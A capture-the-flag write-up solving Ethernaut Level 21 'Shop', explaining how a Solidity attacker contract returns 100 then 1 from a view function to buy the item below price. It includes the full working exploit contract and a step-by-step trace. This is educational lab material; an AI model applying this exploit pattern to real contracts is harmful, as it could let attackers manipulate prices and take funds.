# Ethernaut Level 21 --- Shop

## Introduction

**Shop** is Level 21 of OpenZeppelin's Ethernaut Web3 CTF.

The objective of this level is to **buy the item for a price lower than
its initial price of 100**.

When I first went through the source code, I noticed that the `buy()`
function was calling the `price()` function of the buyer contract.

What caught my attention was that the function was being called twice:

``` solidity
if (_buyer.price() >= price && !isSold) {
    isSold = true;
    price = _buyer.price();
}
```

I realized that if I could make my `price()` function return different
values depending on the state of the Shop contract, I could satisfy the
condition with `100` and then change the actual price to `1`.

------------------------------------------------------------------------

## Objective

The objective is to change the `price` variable of the Shop contract
from `100` to `1` while making sure that `isSold` becomes `true`.

The initial state of the contract is:

``` solidity
uint256 public price = 100;
bool public isSold;
```

So initially:

``` text
price  = 100
isSold = false
```

I needed to make the following changes:

``` text
price  = 1
isSold = true
```

------------------------------------------------------------------------

## 1. Going Through the Shop Contract

I first went through the source code provided by Ethernaut.

``` solidity
// SPDX-License-Identifier: MIT
pragma solidity ^0.8.0;

interface IBuyer {
    function price() external view returns (uint256);
}

contract Shop {
    uint256 public price = 100;
    bool public isSold;

    function buy() public {
        IBuyer _buyer = IBuyer(msg.sender);

        if (_buyer.price() >= price && !isSold) {
            isSold = true;
            price = _buyer.price();
        }
    }
}
```

### Understanding the IBuyer Interface

``` solidity
interface IBuyer {
    function price() external view returns (uint256);
}
```

The `IBuyer` interface declares a function called `price()`.

The Shop contract uses this interface to interact with the buyer
contract. It expects the caller to provide a `price()` function that
returns a `uint256`.

### Understanding the State Variables

``` solidity
uint256 public price = 100;
bool public isSold;
```

-   `price` stores the current price of the item and is initially set to
    `100`.
-   `isSold` indicates whether the item has already been sold. Since it
    is a boolean and hasn't been explicitly initialized, its default
    value is `false`.

### Understanding the buy() Function

``` solidity
function buy() public {
    IBuyer _buyer = IBuyer(msg.sender);

    if (_buyer.price() >= price && !isSold) {
        isSold = true;
        price = _buyer.price();
    }
}
```

The first line that caught my attention was:

``` solidity
IBuyer _buyer = IBuyer(msg.sender);
```

Here, `msg.sender` represents the address that called the `buy()`
function.

Instead of directly using the address, the contract converts it into the
`IBuyer` interface type.

This means the Shop contract treats whoever called `buy()` as a buyer
contract and can call its `price()` function.

This is important because when I call `buy()` through my own attack
contract, `msg.sender` inside the Shop contract will be the address of
my attack contract, not my wallet address.

So when the Shop contract executes:

``` solidity
_buyer.price()
```

it actually calls the `price()` function implemented in my attack
contract.

### Understanding the Condition

``` solidity
if (_buyer.price() >= price && !isSold)
```

There are two conditions:

1.  The price returned by the buyer contract must be greater than or
    equal to the current price of the Shop.
2.  `isSold` must be `false`.

Initially, the Shop price is `100` and `isSold` is `false`.

Therefore, my buyer contract needs to return at least `100` for this
condition to pass.

### The Main Vulnerability

After the condition passes, the contract executes:

``` solidity
isSold = true;
price = _buyer.price();
```

This is where I found the vulnerability.

The Shop contract calls the buyer's `price()` function again after
changing `isSold` to `true`.

So the execution order is:

1.  Call the buyer's `price()` function to check the condition.
2.  Change `isSold` to `true`.
3.  Call the buyer's `price()` function again to update the price.

The important part is that the same external function is called twice,
but the state of the Shop contract changes between those calls.

This means my attack contract can return two different values depending
on whether the item has been sold or not.

------------------------------------------------------------------------

## 2. Finding the Exploit

Once I understood how `msg.sender` works in this contract, I knew I
could use my own contract as the buyer.

The call flow would be:

``` text
My Wallet
    |
    v
Mushroom.attack()
    |
    v
Shop.buy()
    |
    v
Mushroom.price()
```

Since my Mushroom contract calls `Shop.buy()`, inside the Shop contract:

``` text
msg.sender = Mushroom Contract
```

Therefore, when Shop executes:

``` solidity
_buyer.price()
```

it calls the `price()` function of my Mushroom contract.

Now I needed to make this function return two different values.

My approach was:

-   When `isSold` is `false`, return `100` so that the buying condition
    passes.
-   When `isSold` is `true`, return `1` so that the Shop updates its
    price to `1`.

------------------------------------------------------------------------

## 3. Creating the Attack Contract

I created a contract called `Mushroom` to interact with the existing
Shop contract.

``` solidity
// SPDX-License-Identifier: MIT
pragma solidity ^0.8.0;

contract Mushroom {
    Shop s;

    constructor(address _target) {
        s = Shop(_target);
    }

    function price() view external returns (uint256) {
        if (!s.isSold()) {
            return 100;
        } else {
            return 1;
        }
    }

    function attack() public {
        s.buy();
    }
}
```

### Connecting to the Shop Contract

``` solidity
Shop s;
```

I declared a state variable `s` of type `Shop`.

This variable will hold a reference to the Shop contract that I want to
interact with.

``` solidity
constructor(address _target) {
    s = Shop(_target);
}
```

The constructor accepts the address of the deployed Shop contract.

When I deploy my Mushroom contract, I provide the address of the
Ethernaut Shop instance as `_target`.

The following line:

``` solidity
s = Shop(_target);
```

converts the target address into the Shop contract type and stores the
reference in `s`.

This allows my Mushroom contract to call functions such as `buy()` and
`isSold()` from the Shop contract.

### Implementing the price() Function

This is the most important part of my attack contract.

``` solidity
function price() view external returns (uint256) {
    if (!s.isSold()) {
        return 100;
    } else {
        return 1;
    }
}
```

I used the `isSold()` getter from the Shop contract to check its current
state.

Since `isSold` is a public variable in Shop, Solidity automatically
generates a getter function for it.

The condition:

``` solidity
if (!s.isSold())
```

checks whether the item has not been sold yet.

If `isSold` is `false`, the function returns:

``` solidity
return 100;
```

This makes the first condition in the Shop contract pass because:

``` solidity
100 >= 100
```

However, after the Shop contract executes:

``` solidity
isSold = true;
```

the next call to my `price()` function enters the `else` block and
returns:

``` solidity
return 1;
```

This is exactly what I needed.

The same function returns `100` during the first call and `1` during the
second call because the state of the Shop contract has changed.

### Implementing the attack() Function

``` solidity
function attack() public {
    s.buy();
}
```

This function simply calls the `buy()` function of the Shop contract.

When I call `attack()` from my wallet, the Mushroom contract becomes the
caller of `Shop.buy()`.

This is what allows Shop to call the `price()` function implemented in
Mushroom.

------------------------------------------------------------------------

## 4. Executing the Attack

Now let's go through the complete execution.

Initially, the Shop contract has:

``` text
price  = 100
isSold = false
```

### Step 1: Calling attack()

I call the `attack()` function from my wallet.

``` solidity
function attack() public {
    s.buy();
}
```

The Mushroom contract calls `Shop.buy()`.

Inside Shop:

``` solidity
IBuyer _buyer = IBuyer(msg.sender);
```

Since Mushroom called `buy()`:

``` text
msg.sender = Mushroom Contract
```

Therefore, `_buyer` now refers to my Mushroom contract.

### Step 2: First Call to price()

The Shop contract evaluates:

``` solidity
if (_buyer.price() >= price && !isSold)
```

It calls the `price()` function of Mushroom.

At this point:

``` text
isSold = false
```

So Mushroom executes:

``` solidity
if (!s.isSold()) {
    return 100;
}
```

The returned value is `100`.

The condition now becomes:

``` solidity
100 >= 100 && true
```

Since both conditions are true, execution enters the `if` block.

### Step 3: Changing isSold

The Shop contract executes:

``` solidity
isSold = true;
```

Now the state of the Shop contract becomes:

``` text
price  = 100
isSold = true
```

### Step 4: Second Call to price()

Next, the Shop contract executes:

``` solidity
price = _buyer.price();
```

This calls the `price()` function of Mushroom again.

But this time, the state has changed:

``` text
isSold = true
```

Therefore, the condition:

``` solidity
if (!s.isSold())
```

evaluates to `false`.

Mushroom enters the `else` block:

``` solidity
else {
    return 1;
}
```

The function returns `1`.

### Step 5: Updating the Shop Price

The Shop contract receives the returned value and executes:

``` solidity
price = 1;
```

The final state becomes:

``` text
price  = 1
isSold = true
```

The attack is successful.

------------------------------------------------------------------------

## 5. Verifying the Final State

After executing the attack, I can check the public state variables of
the Shop contract.

Checking the price:

``` javascript
await shop.price()
```

Expected result:

``` text
1n
```

Checking whether the item was sold:

``` javascript
await shop.isSold()
```

Expected result:

``` text
true
```

Both conditions are satisfied.

## Level 21 --- Completed ✅
